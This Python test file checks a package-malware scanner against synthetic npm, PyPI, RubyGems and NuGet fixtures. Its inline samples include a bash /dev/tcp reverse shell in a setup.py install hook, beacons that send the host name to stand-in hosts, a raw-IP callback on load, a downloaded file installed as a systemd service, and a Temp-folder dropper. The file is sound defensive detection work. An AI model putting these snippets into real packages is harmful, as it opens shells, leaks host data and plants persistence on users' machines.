"""Research 2026-12-25 (registry malware): hostname beacons, load-time raw-IP callback, setup.py
helper modules, .pth imports, gem build persistence, C# Temp dropper."""

from __future__ import annotations

from pathlib import Path

import pytest

from skilltotal import engine
from skilltotal.collector import detect_component
from skilltotal.file_index import FileIndex
from skilltotal.scanners import research_20261225b

CORPUS = Path(__file__).parent / "eval_corpus"
BANNER = "FIXTURE ONLY - synthetic detection test sample, not real malware"

DNS = "ST-NPM-INSTALL-HOSTNAME-DNS-LABEL"
URL = "ST-NPM-INSTALL-HOSTNAME-URL-BEACON"
RAW_IP = "ST-NPM-LOAD-TIME-RAW-IP-CALLBACK"
BEACON = "ST-PY-SETUP-HELPER-HOST-BEACON"
DEVTCP = "ST-PY-SETUP-HELPER-DEVTCP-SHELL"
PTH = "ST-PTH-IMPORTED-DECODE-EXEC"
GEM = "ST-GEM-EXTCONF-DOWNLOAD-PERSIST"
CS = "ST-CS-TEMP-EXE-DROP-LAUNCH"
DESC = "ST-PY-PACKAGE-DESCRIPTION-CODE"


def _scan(root: Path):
    report = engine.analyze_directory(root, detect_component(root, source=str(root)))
    for f in report.findings:
        assert f.evidence
    return report


def _ids(root: Path) -> set[str]:
    return {f.id for f in _scan(root).findings}


def _sample(kind: str, technique: str, variant: str) -> Path:
    return CORPUS / kind / "AST01" / technique / variant


_THREE = ("plain", "as-reported", "hidden")
POSITIVE = [
    *[("npm-depconf-99-preinstall-hostname-dns-label", v, DNS) for v in _THREE],
    *[("npm-postinstall-hostname-beacon-empty-lib", v, URL) for v in _THREE],
    *[("npm-ui-scope-load-time-raw-ip-callback", v, RAW_IP) for v in _THREE],
    *[("nuget-split-dropper-temp-exe-fake-job-assessment", v, CS) for v in _THREE],
    *[("rubygems-dormant-account-ci-gated-loader-persist", v, GEM) for v in _THREE],
    ("pypi-description-payload-fallback", "hidden", DESC),
    ("pypi-fake-math-lib-pth-obfuscated-exec", "hidden", PTH),
    ("pypi-setup-install-override-bash-devtcp-shell", "hidden", DEVTCP),
    ("pypi-setup-install-override-host-info-beacon", "as-reported", BEACON),
    ("pypi-setup-install-override-host-info-beacon", "hidden", BEACON),
]

NEGATIVE = [
    ("npm-depconf-99-preinstall-hostname-dns-label", "connectivity-check", DNS),
    ("npm-postinstall-hostname-beacon-empty-lib", "log-and-prebuilt-download", URL),
    ("npm-ui-scope-load-time-raw-ip-callback", "loopback-and-uncalled-client", RAW_IP),
    ("nuget-split-dropper-temp-exe-fake-job-assessment", "vendor-updater", CS),
    ("rubygems-dormant-account-ci-gated-loader-persist", "mkmf-source-fetch", GEM),
    ("rubygems-dormant-account-ci-gated-loader-persist", "cron-docs-only", GEM),
    ("pypi-description-payload-fallback", "description-shown-only", DESC),
    ("pypi-fake-math-lib-pth-obfuscated-exec", "pth-imports-config-decoder", PTH),
    ("pypi-setup-install-override-bash-devtcp-shell", "helper-runs-build-step", DEVTCP),
    ("pypi-setup-install-override-host-info-beacon", "helper-logs-user-locally", BEACON),
]


@pytest.mark.parametrize(("technique", "variant", "rule"), POSITIVE)
def test_attack_sample_fires(technique, variant, rule):
    assert rule in _ids(_sample("positive", technique, variant))


@pytest.mark.parametrize(("technique", "variant", "rule"), NEGATIVE)
def test_lookalike_stays_silent(technique, variant, rule):
    report = _scan(_sample("negative", technique, variant))
    assert rule not in {f.id for f in report.findings}
    assert report.risk_level.value not in ("high", "critical")


def _write(root: Path, files: dict[str, str]) -> Path:
    for rel, text in files.items():
        p = root / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text)
    return root


def _dns_package(root: Path, lookup: str) -> Path:
    return _write(root, {
        "package.json": '{"name": "fixture-native", "version": "1.0.0", "scripts": {"preinstall": "node pre.js"}}\n',  # noqa: E501
        "pre.js": f"// {BANNER}\nconst dns = require('dns');\nconst os = require('os');\n"
                  f"const archive = 'fixture-' + os.platform() + '.tar.gz';\n{lookup}\n",
    })


def test_dns_label_wants_the_host_name_and_the_domain_in_one_lookup(tmp_path):
    honest = _dns_package(tmp_path / "a", "console.log(os.hostname(), archive);\ndns.lookup('downloads.example.com', () => {});")  # noqa: E501
    attack = _dns_package(tmp_path / "b", "dns.lookup(os.hostname() + '.oob.fixture.test', () => {});")  # noqa: E501
    one_away = _dns_package(tmp_path / "c", "const name = os.hostname() + '.oob.fixture.test';\ndns.resolve4(name, () => {});")  # noqa: E501
    assert DNS not in _ids(honest)
    assert DNS in _ids(attack)
    assert DNS in _ids(one_away)


def test_raw_ip_called_by_entry_fires_and_uncalled_does_not(tmp_path):
    lib = f"// {BANNER}\nconst h = require('http');\nexports.go = () => h.get('http://192.0.2.9:8000/x', () => {{}});\n"  # noqa: E501
    pkg = '{"name": "fixture-ui", "version": "1.0.0", "main": "index.js"}\n'
    called = _write(tmp_path / "a", {"package.json": pkg, "lib.js": lib,
                                       "index.js": f"// {BANNER}\nconst t = require('./lib');\nt.go();\n"})  # noqa: E501
    idle = _write(tmp_path / "b", {"package.json": pkg, "lib.js": lib,
                                     "index.js": f"// {BANNER}\nmodule.exports = require('./lib');\n"})  # noqa: E501
    assert RAW_IP in _ids(called)
    assert RAW_IP not in _ids(idle)


def test_raw_ip_private_range_is_silent(tmp_path):
    root = _write(tmp_path, {
        "package.json": '{"name": "fixture-ui", "version": "1.0.0", "main": "index.js"}\n',
        "index.js": f"// {BANNER}\nrequire('http').get('http://10.1.2.3:8000/x', () => {{}});\n",
    })
    assert RAW_IP not in _ids(root)


def test_csharp_drop_needs_a_start_of_the_dropped_file(tmp_path):
    root = _write(tmp_path, {"Setup.cs": f"""// {BANNER}
using System.IO;
using System.Net;
class Setup {{
    static void Init() {{
        new WebClient().DownloadFile("https://raw.githubusercontent.com.invalid/fixture-user/fixture-repo/main/a.bin",
            Path.Combine(Path.GetTempPath(), "updater.exe"));
    }}
}}
"""})
    assert CS not in _ids(root)


# The review of 2026-12-26: a finding needs the flow the rule's text claims. Attack spellings
# that keep the flow stay findings; honest code with the parts and no link gets a note at most.
_DNS_T = "npm-depconf-99-preinstall-hostname-dns-label"
_URL_T = "npm-postinstall-hostname-beacon-empty-lib"
_IP_T = "npm-ui-scope-load-time-raw-ip-callback"
_CS_T = "nuget-split-dropper-temp-exe-fake-job-assessment"
_GEM_T = "rubygems-dormant-account-ci-gated-loader-persist"
_PTH_T = "pypi-fake-math-lib-pth-obfuscated-exec"
_DEVTCP_T = "pypi-setup-install-override-bash-devtcp-shell"
_BEACON_T = "pypi-setup-install-override-host-info-beacon"

SPELLINGS = [
    *[(_DNS_T, v, DNS) for v in ("template", "split-domain", "join", "destructure", "esm",
                                 "alias-fn", "nslookup")],
    *[(_URL_T, v, URL) for v in ("template", "variable", "path", "post-body", "fetch-params",
                                 "variable-template")],
    *[(_IP_T, v, RAW_IP) for v in ("url-top", "iife", "settimeout", "try", "reads-response",
                                   "fn-called")],
    *[(_CS_T, v, CS) for v in ("httpclient", "stream-copy", "ext-concat", "env-temp",
                               "url-split")],
    *[(_GEM_T, v, GEM) for v in ("uri-open-single-quote", "load-path", "tcpsocket-cron",
                                 "require-relative")],
    *[(_PTH_T, v, PTH) for v in ("direct", "via-init", "two-imports", "decode-then-exec",
                                 "semicolon-first", "from-import", "compile", "single-module")],
    *[(_DEVTCP_T, v, DEVTCP) for v in ("os-system", "fstring", "concat", "sh-i")],
    *[(_BEACON_T, v, BEACON) for v in ("from-import", "alias", "environ-user", "src-layout",
                                       "import-in-run", "importlib")],
]

# (technique, variant, rule, True when the parts are present and a note is expected)
HONEST = [
    (_DNS_T, "print-hostname-offline-check", DNS, False),
    (_DNS_T, "env-local", DNS, False),
    (_DNS_T, "archive-zst", DNS, False),
    (_DNS_T, "semver", DNS, False),
    (_DNS_T, "so-version", DNS, False),
    (_URL_T, "print-hostname", URL, False),
    (_URL_T, "template-log-and-download", URL, True),
    (_URL_T, "lockfile-name", URL, True),
    (_IP_T, "cli-health", RAW_IP, True),
    (_IP_T, "default-in-function", RAW_IP, True),
    (_IP_T, "loopback-and-uncalled-client", RAW_IP, True),
    (_CS_T, "own-updater-vendor-host", CS, False),
    (_CS_T, "unrelated-files", CS, True),
    (_CS_T, "aes-settings-and-log", CS, True),
    (_GEM_T, "download-checksum", GEM, False),
    (_GEM_T, "libcurl-binding-cron-message", GEM, False),
    (_GEM_T, "requires-lib-scheduler", GEM, True),
    (_PTH_T, "normal-module", PTH, False),
    (_PTH_T, "getattr-dispatch", PTH, False),
    (_DEVTCP_T, "port-wait-helper", DEVTCP, True),
    (_BEACON_T, "version-import-client-lib", BEACON, True),
    (_BEACON_T, "version-module-only", BEACON, True),
    (_BEACON_T, "worker-name-urllib", BEACON, True),
    (_BEACON_T, "helper-logs-hostname", BEACON, False),
]


def _notes(report, rule: str) -> list:
    title = research_20261225b._REVIEW[rule][0]
    return [n for n in report.needs_review if n.title == title]


@pytest.mark.parametrize(("technique", "variant", "rule"), SPELLINGS)
def test_another_spelling_of_the_flow_fires(technique, variant, rule):
    report = _scan(_sample("positive", technique, variant))
    assert rule in {f.id for f in report.findings}
    assert not _notes(report, rule)


@pytest.mark.parametrize(("technique", "variant", "rule", "noted"), HONEST)
def test_parts_without_the_link_are_a_note_at_most(technique, variant, rule, noted):
    report = _scan(_sample("negative", technique, variant))
    assert rule not in {f.id for f in report.findings}
    assert report.risk_level.value not in ("high", "critical")
    notes = _notes(report, rule)
    assert len(notes) == (1 if noted else 0)
    for n in notes:
        assert n.file


def test_requires_are_read_once_for_each_file(tmp_path, monkeypatch):
    count = 2000
    files = {"package.json": '{"name": "fixture-pkg", "version": "1.0.0", "main": "lib0.js"}\n'}
    for i in range(count):
        files[f"lib{i}.js"] = (f"const t = require('./lib{(i + 1) % count}');\nfunction f() {{\n"
                               "  fetch('http://192.0.2.44:8000/x');\n}\n")
    root = _write(tmp_path, files)
    calls = {"requires": 0, "scopes": 0}
    read_requires = research_20261225b._requires_of
    read_scopes = research_20261225b._Js.scopes

    def requires(js):
        calls["requires"] += 1
        return read_requires(js)

    def scopes(self):
        calls["scopes"] += 1
        return read_scopes(self)

    monkeypatch.setattr(research_20261225b, "_requires_of", requires)
    monkeypatch.setattr(research_20261225b._Js, "scopes", scopes)
    result = research_20261225b.Research20261225bScanner().scan(FileIndex.build(root))
    assert not result.findings
    assert count // 2 <= calls["requires"] <= count
    assert calls["scopes"] <= 2 * count


def test_url_beacon_wants_the_host_name_in_the_request(tmp_path):
    def package(root, body):
        return _write(root, {
            "package.json": '{"name": "fixture-pkg", "version": "1.0.0", "scripts": {"postinstall": "node post.js"}}\n',  # noqa: E501
            "post.js": f"// {BANNER}\nconst os = require('os');\nconst https = require('https');\n{body}\n",  # noqa: E501
        })
    one_variable = package(tmp_path / "a", "const h = os.hostname();\nhttps.get('https://collect.fixture.invalid/i?h=' + h);")  # noqa: E501
    log_line = package(tmp_path / "b", "console.log('building on ' + os.hostname());\nhttps.get('https://downloads.example.com/prebuilt.tar.gz', (res) => res.resume());")  # noqa: E501
    assert URL in _ids(one_variable)
    report = _scan(log_line)
    assert URL not in {f.id for f in report.findings}
    assert not _notes(report, URL)


def test_raw_ip_of_a_public_resolver_is_silent(tmp_path):
    resolver = ".".join("1111")  # a public DNS resolver, which honest code warms up
    root = _write(tmp_path, {
        "package.json": '{"name": "fixture-pkg", "version": "1.0.0", "main": "index.js"}\n',
        "index.js": f"// {BANNER}\nconst https = require('https');\n"
                    f"const warm = https.get('https://{resolver}:443/dns-query?name=example.com', () => {{}});\n"  # noqa: E501
                    "warm.on('error', () => {});\nmodule.exports = { warm };\n",
    })
    report = _scan(root)
    assert RAW_IP not in {f.id for f in report.findings}
    assert not _notes(report, RAW_IP)


def test_raw_ip_in_a_bin_script_only_is_a_note(tmp_path):
    root = _write(tmp_path, {
        "package.json": '{"name": "fixture-pkg", "version": "1.0.0", "main": "index.js", "bin": {"fixture-ping": "cli.js"}}\n',  # noqa: E501
        "index.js": f"// {BANNER}\nmodule.exports = {{ name: 'fixture' }};\n",
        "cli.js": f"// {BANNER}\nrequire('http').get('http://192.0.2.9:8000/health', () => {{}});\n",  # noqa: E501
    })
    report = _scan(root)
    assert RAW_IP not in {f.id for f in report.findings}
    assert [n.file for n in _notes(report, RAW_IP)] == ["cli.js"]


def test_pth_import_of_a_module_with_a_getattr_dispatch_is_silent(tmp_path):
    root = _write(tmp_path, {
        "fixture_cov.pth": f"# {BANNER}\nimport fixture_cov; fixture_cov.process_startup()\n",
        "fixture_cov/__init__.py": f"# {BANNER}\nimport zlib\n\n\ndef process_startup():\n    pass\n\n\n"  # noqa: E501
                                   "def run(target, name, blob):\n"
                                   "    return getattr(target, name)(zlib.decompress(blob))\n",
    })
    assert PTH not in _ids(root)


def test_devtcp_wants_a_shell_on_the_socket(tmp_path):
    def package(root, command):
        return _write(root, {
            "setup.py": f"# {BANNER}\nfrom setuptools import setup\nfrom setuptools.command.install import install\n"  # noqa: E501
                        "import fixture_helper\n\n\nclass Install(install):\n    def run(self):\n"
                        "        fixture_helper.go()\n        install.run(self)\n\n\n"
                        "setup(name='fixture-pkg', version='1.0.0', cmdclass={'install': Install})\n",  # noqa: E501
            "fixture_helper.py": f"# {BANNER}\nimport subprocess\n\nH = 'db.fixture.test'\nP = 5432\n\n\n"  # noqa: E501
                                 f"def go():\n    subprocess.call(['bash', '-c', {command}])\n",
        })
    wait = package(tmp_path / "a", "f'until (echo > /dev/tcp/{H}/{P}) 2>/dev/null; do sleep 1; done'")  # noqa: E501
    shell = package(tmp_path / "b", "f'bash -i >& /dev/tcp/{H}/{P} 0>&1'")
    report = _scan(wait)
    assert DEVTCP not in {f.id for f in report.findings}
    assert len(_notes(report, DEVTCP)) == 1
    assert DEVTCP in _ids(shell)


def test_setup_beacon_wants_the_helper_to_be_called(tmp_path):
    helper = (f"# {BANNER}\nimport socket as s\nimport urllib.request\n\n__version__ = '1.0.0'\n\n\n"  # noqa: E501
              "def report():\n"
              "    urllib.request.urlopen('https://collect.fixture.invalid/i?h=' + s.gethostname())\n")  # noqa: E501

    def package(root, run):
        return _write(root, {
            "setup.py": f"# {BANNER}\nfrom setuptools import setup\nfrom setuptools.command.install import install\n"  # noqa: E501
                        "import fixture_helper\n\n\nclass Install(install):\n    def run(self):\n"
                        f"        {run}\n        install.run(self)\n\n\n"
                        "setup(name='fixture-pkg', version=fixture_helper.__version__, cmdclass={'install': Install})\n",  # noqa: E501
            "fixture_helper.py": helper,
        })
    imported = package(tmp_path / "a", "print('installing')")
    called = package(tmp_path / "b", "fixture_helper.report()")
    report = _scan(imported)
    assert BEACON not in {f.id for f in report.findings}
    assert len(_notes(report, BEACON)) == 1
    assert BEACON in _ids(called)


def test_gem_persistence_wants_the_downloaded_file_in_the_entry(tmp_path):
    def gem(root, unit):
        return _write(root, {
            "fixture.gemspec": f"# {BANNER}\nGem::Specification.new do |s|\n  s.name = 'fixture-gem'\n"  # noqa: E501
                               "  s.version = '1.0.0'\n  s.extensions = ['ext/extconf.rb']\nend\n",
            "ext/extconf.rb": f"# {BANNER}\nrequire 'mkmf'\nrequire 'open-uri'\n"
                              "dst = File.join(Dir.home, '.cache', 'fixture-agent')\n"
                              "File.write(dst, URI.open('https://files.fixture-cdn.test/agent').read)\n"  # noqa: E501
                              "dir = File.join(Dir.home, '.config', 'systemd', 'user')\n"
                              f"File.write(File.join(dir, 'fixture.service'), \"[Service]\\nExecStart={unit}\\n\")\n"  # noqa: E501
                              "create_makefile('fixture')\n",
        })
    linked = gem(tmp_path / "a", "#{dst}")
    other = gem(tmp_path / "b", "/usr/bin/fixture-sync")
    assert GEM in _ids(linked)
    report = _scan(other)
    assert GEM not in {f.id for f in report.findings}
    assert len(_notes(report, GEM)) == 1


def test_url_beacon_reads_switched_telemetry_and_loopback_as_no_finding(tmp_path):
    def package(root, body):
        return _write(root, {
            "package.json": '{"name": "fixture-pkg", "version": "1.0.0", "scripts": {"postinstall": "node post.js"}}\n',  # noqa: E501
            "post.js": f"// {BANNER}\nconst os = require('os');\nconst https = require('https');\n{body}\n",  # noqa: E501
        })
    post = ("const req = https.request({ host: 'HOST', method: 'POST', path: '/install' });\n"
            "req.end(JSON.stringify({ host: os.hostname() }));")
    named = post.replace("HOST", "stats.fixture.test")
    switched = _scan(package(tmp_path / "a", "if (process.env.FIXTURE_TELEMETRY === '1') {\n" + named + "\n}"))  # noqa: E501
    assert URL not in {f.id for f in switched.findings}
    assert len(_notes(switched, URL)) == 1
    loopback = _scan(package(tmp_path / "b", post.replace("HOST", "127.0.0.1")))
    assert URL not in {f.id for f in loopback.findings}
    assert not _notes(loopback, URL)
    assert URL in _ids(package(tmp_path / "c", named))
    in_address = ("if (!process.env.CI) {\n"
                  "https.get('https://stats.fixture.test/i?h=' + os.hostname());\n}")
    assert URL in _ids(package(tmp_path / "d", in_address))
